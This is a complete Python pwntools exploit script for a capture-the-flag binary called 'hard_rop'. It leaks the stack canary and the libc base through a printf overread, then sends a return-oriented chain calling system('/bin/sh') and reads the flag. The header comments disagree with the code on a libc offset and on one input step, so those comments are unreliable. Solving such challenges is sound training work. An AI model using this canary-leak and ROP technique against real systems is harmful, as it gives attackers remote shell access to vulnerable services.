#!/usr/bin/env python3
"""
hard_rop exploit — Task II-3
============================
Binary: hard_rop (PIE + canary + NX, Ubuntu 24.04)
libc:   libc.so.6 (provided)

Stack layout in awesome() [rbp-relative]:
  buf        [rbp-0x20] : 16 bytes  (offset  0 from buf[0])
  padding    [rbp-0x10] :  8 bytes  (offset 16)
  canary     [rbp-0x08] :  8 bytes  (offset 24)  canary[0] = 0x00 always
  saved_rbp  [rbp+0x00] :  8 bytes  (offset 32)  = main_rbp
  ret_addr   [rbp+0x08] :  8 bytes  (offset 40)  = PIE + 0x13a9
  main_loc0  [rbp+0x10] :  8 bytes  (offset 48)  main local (uninit)
  main_loc1  [rbp+0x18] :  8 bytes  (offset 56)  main local (uninit)
  main_sav   [rbp+0x20] :  8 bytes  (offset 64)  = __libc_start_call_main's rbp
  libc_ret   [rbp+0x28] :  8 bytes  (offset 72)  = libc_base + LIBC_RET_FROM_MAIN

awesome_rbp = main_rbp - 0x20  (main allocates 16 bytes + call pushes 8 + push rbp = 32 = 0x20)

Exploit strategy (3 awesome() iterations):

  ITERATION 1 – leak canary:
    First read:  25 x 'A'  (overwrite canary[0] with 0x41, so printf continues past it)
    Printf leaks: [25 As][canary[1..7]] + more stack…
    Extract: canary = b'\x00' + after[25:32]
    Second read: 'A' (harmless, 1 byte)

  ITERATION 2 – leak libc base:
    First read:  72 bytes
      bytes  0-23: 'A'*24  (buf + padding, no canary yet)
      byte   24:   0x41    (overwrite canary[0] so printf keeps going)
      bytes 25-31: canary[1..7]  (preserve known canary bytes)
      bytes 32-71: 'B'*40  (all non-null: overwrite saved_rbp through main_sav)
    Printf leaks: [72 bytes ours][libc_ret_addr[0..5]] then null-stop
    Extract: libc_base = u64(after[72:78] + b'\x00\x00') - LIBC_RET_FROM_MAIN
    Second read:  ROP chain (described below)

  ROP CHAIN (sent as second read of iteration 2):
    buf(16) + pad(8) + canary(8) + fake_rbp(8) +
    ret_gadget  (stack alignment) +
    pop_rdi_ret +
    /bin/sh addr +
    system addr

  After shell: send 'cat /flag.txt\\n' to print flag.

Libc offsets (from provided libc.so.6):
  LIBC_RET_FROM_MAIN  = 0x47382   (return addr from main → __libc_start_call_main)
  LIBC_RET_GADGET     = 0x2882f   (ret)
  LIBC_POP_RDI_RET    = 0x10f75b  (pop rdi; ret)
  LIBC_SYSTEM         = 0x58750   (system)
  LIBC_BINSH          = 0x1cb42f  (/bin/sh string)
"""

import sys
from pwn import *

# ── libc offsets (from libc.so.6 provided with challenge) ────────────────────
LIBC_RET_FROM_MAIN = 0x2a1ca   # ret addr from main: after 'call rax' (main ptr) in libc anon fn @ 0x2a181
LIBC_RET_GADGET    = 0x2882f   # ret  (for stack alignment before system)
LIBC_POP_RDI_RET   = 0x10f75b  # pop rdi; ret
LIBC_SYSTEM        = 0x58750   # system()
LIBC_BINSH         = 0x1cb42f  # "/bin/sh"


def parse_leak(raw_data, our_len):
    """
    Given data received after 'CSC2026 and ', extract the bytes that come
    immediately after our payload (= leaked stack bytes).
    Returns bytes after our_len bytes in the %s output, up to ' are awesome'.
    """
    prefix = b'CSC2026 and '
    idx = raw_data.find(prefix)
    if idx == -1:
        return b''
    after = raw_data[idx + len(prefix):]
    # Everything after our payload and before ' are awesome' is the stack leak
    end = after.find(b' are awesome')
    chunk = after[:end] if end >= 0 else after
    return chunk[our_len:]  # skip our own bytes


def main():
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <host> <port>", file=sys.stderr)
        sys.exit(1)

    host = sys.argv[1]
    port = int(sys.argv[2])

    context.arch    = 'amd64'
    context.log_level = 'warning'

    io = remote(host, port)

    # ── ITERATION 1: leak canary ──────────────────────────────────────────────
    io.recvuntil(b'awesome: ')

    # Send 25 'A' bytes: fills buf(16) + padding(8) + canary[0] (overwrite with 'A')
    io.send(b'A' * 25)

    # Receive until 'Input: ' (collects the printf output + the "Input: " prompt)
    data1 = io.recvuntil(b'Input: ')

    # Parse canary: after our 25 A's, next 7 bytes = canary[1..7]
    leak1     = parse_leak(data1, 25)
    if len(leak1) < 7:
        print("[!] canary leak too short — possible null byte in canary; retry", file=sys.stderr)
        io.close()
        sys.exit(1)

    canary_high = leak1[:7]                      # canary bytes 1..7
    canary_val  = u64(b'\x00' + canary_high)     # byte 0 is always 0x00
    log.info(f"Canary:    {hex(canary_val)}")

    # Second read: restore canary so awesome() returns cleanly to main's while loop.
    # Without this, the corrupted canary[0] (= 0x41) triggers __stack_chk_fail.
    # We write buf(16) + padding(8) + real_canary(8) = 32 bytes, leaving ret_addr untouched.
    io.send(b'A' * 16 + b'B' * 8 + p64(canary_val))

    # ── ITERATION 2: leak libc base + deliver ROP ────────────────────────────
    io.recvuntil(b'awesome: ')

    # Build 72-byte payload for the first read:
    #   bytes  0-23: 'A'*24            (buf + padding)
    #   byte   24:   0x41              (overwrite canary[0] so printf continues)
    #   bytes 25-31: canary[1..7]      (preserve original canary bytes)
    #   bytes 32-71: 'B'*40            (all non-null — overwrites saved_rbp through main_sav)
    payload_leak = b'A' * 24 + b'\x41' + canary_high + b'B' * 40  # total = 72 bytes
    io.send(payload_leak)

    # Receive until 'Input: '
    data2 = io.recvuntil(b'Input: ')

    # Parse libc ret addr: after our 72 bytes, next 6 bytes = libc_ret_addr (little-endian)
    leak2 = parse_leak(data2, 72)
    if len(leak2) < 6:
        print("[!] libc leak too short — possible 0x0a in libc address; retry", file=sys.stderr)
        io.close()
        sys.exit(1)

    libc_ret_val = u64(leak2[:6] + b'\x00\x00')
    libc_base    = libc_ret_val - LIBC_RET_FROM_MAIN

    log.info(f"Libc ret:  {hex(libc_ret_val)}")
    log.info(f"Libc base: {hex(libc_base)}")

    if libc_base & 0xfff != 0:
        print(f"[!] libc base not page-aligned: {hex(libc_base)} — check LIBC_RET_FROM_MAIN",
              file=sys.stderr)
        io.close()
        sys.exit(1)

    # Compute absolute gadget / function addresses
    ret_gadget  = libc_base + LIBC_RET_GADGET
    pop_rdi_ret = libc_base + LIBC_POP_RDI_RET
    binsh_addr  = libc_base + LIBC_BINSH
    system_addr = libc_base + LIBC_SYSTEM

    # ── Build ROP payload (second read of iteration 2) ───────────────────────
    #
    # Stack after 'leave; ret' in awesome():
    #   rsp → ret_gadget  (offset 40 in payload, = awesome_rbp + 8 after leave)
    #
    # ROP trace (awesome_rbp = 16n, so all offsets mod 16 shown):
    #   leave → rsp = awesome_rbp + 8   (mod16 = 8)
    #   ret   → rip = ret_gadget, rsp = awesome_rbp + 16   (mod16 = 0)
    #   ret   → rip = pop_rdi_ret, rsp = awesome_rbp + 24  (mod16 = 8)
    #   pop rdi → rdi = /bin/sh, rsp = awesome_rbp + 32    (mod16 = 0)
    #   ret   → rip = system, rsp = awesome_rbp + 40       (mod16 = 8)  ← ABI: rsp ≡ 8 mod 16 ✓
    #
    payload_rop  = b'A' * 16           # buf
    payload_rop += b'B' * 8            # padding
    payload_rop += p64(canary_val)     # canary (restored — check passes)
    payload_rop += p64(0xdeadbeefcafe) # fake saved_rbp (don't care)
    payload_rop += p64(ret_gadget)     # ret gadget — stack alignment
    payload_rop += p64(pop_rdi_ret)    # pop rdi; ret
    payload_rop += p64(binsh_addr)     # "/bin/sh"
    payload_rop += p64(system_addr)    # system("/bin/sh")

    io.send(payload_rop)

    # ── Interact with the shell to get the flag ───────────────────────────────
    # Give the shell a moment, then read the flag
    io.sendline(b'cat /flag.txt')

    output = io.recvall(timeout=5)
    decoded = output.decode(errors='replace')
    for line in decoded.splitlines():
        if 'FLAG' in line or 'CSC' in line:
            print(line)
            io.close()
            return

    # If no FLAG found, print everything received
    print(decoded)
    io.close()


if __name__ == '__main__':
    main()
